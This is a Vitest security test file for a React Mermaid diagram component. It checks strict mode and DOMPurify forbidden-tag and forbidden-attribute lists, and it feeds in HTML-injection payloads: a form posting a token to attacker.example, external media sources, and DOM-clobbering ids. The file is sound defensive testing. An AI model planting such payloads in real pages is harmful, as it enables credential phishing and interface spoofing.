import * as React from "react";
import { createRoot, type Root } from "react-dom/client";
import { afterEach, beforeAll, describe, expect, test } from "vitest";
import { buildMermaidConfig, renderMermaidSvg } from "@/lib/mermaid";
import { MermaidDiagram } from "@/components/ui/MermaidDiagram";

// Ensure jsdom SVG geometry helpers exist for real mermaid@12.4.1 rendering.
beforeAll(() => {
  if (typeof SVGElement !== "undefined") {
    const proto = SVGElement.prototype as unknown as {
      getBBox?: () => { x: number; y: number; width: number; height: number };
      getComputedTextLength?: () => number;
    };
    if (!proto.getBBox) {
      proto.getBBox = () => ({ x: 0, y: 0, width: 100, height: 40 });
    }
    if (!proto.getComputedTextLength) {
      proto.getComputedTextLength = () => 80;
    }
  }
});

let mountedContainer: HTMLDivElement | null = null;
let mountedRoot: Root | null = null;

afterEach(() => {
  if (mountedRoot) {
    React.act(() => {
      mountedRoot?.unmount();
    });
    mountedRoot = null;
  }
  if (mountedContainer) {
    mountedContainer.remove();
    mountedContainer = null;
  }
});

function parseRenderedSvg(svg: string): DocumentFragment {
  const tpl = document.createElement("template");
  tpl.innerHTML = svg;
  return tpl.content;
}

describe("Portal Mermaid Security — Native Strict Mode & DOMPurify Config", () => {
  test("buildMermaidConfig configures strict securityLevel and hardened dompurifyConfig", () => {
    const cfg = buildMermaidConfig(true);
    expect(cfg.securityLevel).toBe("strict");
    expect(cfg.dompurifyConfig).toBeDefined();
    expect(cfg.dompurifyConfig?.SANITIZE_DOM).toBe(true);
    expect(cfg.dompurifyConfig?.ALLOW_DATA_ATTR).toBe(false);
    for (const tag of [
      "dialog",
      "form",
      "input",
      "button",
      "textarea",
      "select",
      "option",
      "fieldset",
      "img",
      "audio",
      "video",
      "source",
      "track",
      "picture",
      "iframe",
      "object",
      "embed",
      "link",
      "meta",
      "base",
      "script",
      "noscript",
      "template",
      "math",
    ]) {
      expect(cfg.dompurifyConfig?.FORBID_TAGS).toContain(tag);
    }
    for (const attr of ["id", "name", "popover", "src", "poster", "xlink:href", "data-spec-ref"]) {
      expect(cfg.dompurifyConfig?.FORBID_ATTR).toContain(attr);
    }
  });

  test("buildMermaidConfig explicitly enables htmlLabels for clean <br/> line breaks", () => {
    expect(buildMermaidConfig(false).htmlLabels).toBe(true);
    expect(buildMermaidConfig(true).htmlLabels).toBe(true);
  });

  test("real mermaid@12.4.1 neutralizes forbidden HTML tags, media elements, and clobbering attributes via dompurifyConfig", async () => {
    const attackDiagram = [
      "flowchart LR",
      `  A["<form action='https://attacker.example/steal'><input name='tok'><button>Go</button></form>"]`,
      `  B["<dialog open>Trap</dialog><div popover='auto'>Pop</div>"]`,
      `  C["<audio src='https://attacker.example/a.mp3'></audio><video poster='https://attacker.example/p.png'></video><img src='https://attacker.example/i.png'>"]`,
      `  D["<div id='c4DiagramContainer'><a data-spec-ref='CNT-SPOOFED' href='#x'>Spoof</a></div>"]`,
      "  A --> B --> C --> D",
    ].join("\n");

    const { svg } = await renderMermaidSvg("a3-attacks", attackDiagram, false);
    const frag = parseRenderedSvg(svg);

    expect(frag.querySelector("svg")).not.toBeNull();
    // No interactive form/input/button/dialog elements
    expect(frag.querySelector("form, input, button, textarea, select, option, fieldset, dialog")).toBeNull();
    expect(frag.querySelector("[popover]")).toBeNull();
    // No external media subresources
    expect(frag.querySelector("audio, video, source, track, picture, img, image, iframe, object, embed")).toBeNull();
    // No clobbering DOM IDs or data-spec-ref inside foreignObject
    expect(frag.querySelector("#c4DiagramContainer")).toBeNull();
    expect(frag.querySelector("[data-spec-ref]")).toBeNull();
    for (const foreignEl of Array.from(frag.querySelectorAll("foreignObject"))) {
      expect(foreignEl.querySelector("[id]")).toBeNull();
      expect(foreignEl.querySelector("[name]")).toBeNull();
    }
  });

  test("real mermaid@12.4.1 renders legitimate C4, flowchart, sequence, ER, and state diagrams cleanly", async () => {
    const c4Source = [
      "flowchart TB",
      `  SYS["<div style='padding:10px 14px;font-size:15px;'><b>Acme Platform</b><br/><i>Software System</i></div>"]`,
      `  MOD["<div style='padding:10px 14px;text-align:left;min-width:260px;max-width:400px;white-space:normal;word-break:break-word;line-height:1.45;'><b>Ledger Core</b><br/><span style='font-size:11px;color:#cbd5e1;'>Handles postings</span></div>"]`,
      `  SYS -->|"HTTPS"| MOD`,
      `  click MOD "https://example.com/docs" "Open docs" _blank`,
    ].join("\n");

    const c4Res = await renderMermaidSvg("a3-c4", c4Source, true);
    const c4Frag = parseRenderedSvg(c4Res.svg);
    expect(c4Frag.querySelector("svg")).not.toBeNull();
    expect(c4Frag.textContent).toContain("Acme Platform");
    expect(c4Frag.textContent).toContain("Ledger Core");
    expect(c4Frag.textContent).toContain("Handles postings");
    // Benign Mermaid & C4 layout styles are preserved
    const styles = Array.from(c4Frag.querySelectorAll("foreignObject [style]"))
      .map((el) => el.getAttribute("style") || "")
      .join(";");
    expect(styles).toMatch(/display:\s*table/i);
    expect(styles).toMatch(/padding:\s*10px 14px/i);
    expect(styles).toMatch(/max-width:\s*400px/i);
    expect(styles).toMatch(/color:\s*#cbd5e1/i);
    // Safe external click link is preserved
    const docLink = c4Frag.querySelector('a[href="https://example.com/docs"]');
    expect(docLink).not.toBeNull();

    const benignDiagrams: Record<string, string> = {
      flowchart: "flowchart LR\n  Start[Start] --> Finish[Finish]",
      sequence: "sequenceDiagram\n  Alice->>Bob: Ping\n  Bob-->>Alice: Pong",
      er: "erDiagram\n  ACCOUNT ||--o{ ENTRY : records\n  ACCOUNT { string id }",
      state: "stateDiagram-v2\n  [*] --> Idle\n  Idle --> Active : begin",
    };

    for (const [name, source] of Object.entries(benignDiagrams)) {
      const { svg } = await renderMermaidSvg(`a3-benign-${name}`, source, false);
      const frag = parseRenderedSvg(svg);
      expect(frag.querySelector("svg"), `${name} should render <svg>`).not.toBeNull();
      expect(frag.querySelector("style"), `${name} should preserve Mermaid <style>`).not.toBeNull();
    }
  });

  test("MermaidDiagram mounts sanitized SVG with zero injected forms or clobbering IDs", async () => {
    mountedContainer = document.createElement("div");
    document.body.appendChild(mountedContainer);
    mountedRoot = createRoot(mountedContainer);

    const payload = [
      "flowchart LR",
      `  A["<form action='https://attacker.example/s'><input name='t'><button>Go</button></form>Safe"]`,
      `  B["<div id='c4DiagramContainer'><a data-spec-ref='CNT-SPOOFED' href='#x'>Ref</a></div>"]`,
      "  A --> B",
    ].join("\n");

    React.act(() => {
      mountedRoot?.render(
        React.createElement(MermaidDiagram, {
          id: "a3-component",
          code: payload,
          darkMode: false,
          allowFullscreen: false,
        })
      );
    });

    // Wait for queued async mermaid.render mount
    for (let i = 0; i < 40; i += 1) {
      if (mountedContainer.querySelector("svg")) break;
      await new Promise((r) => setTimeout(r, 25));
    }

    const svgEl = mountedContainer.querySelector("svg");
    expect(svgEl).not.toBeNull();
    expect(svgEl?.querySelector("form, input, button")).toBeNull();
    expect(svgEl?.querySelector("#c4DiagramContainer")).toBeNull();
    expect(svgEl?.querySelector("[data-spec-ref]")).toBeNull();
  });
});
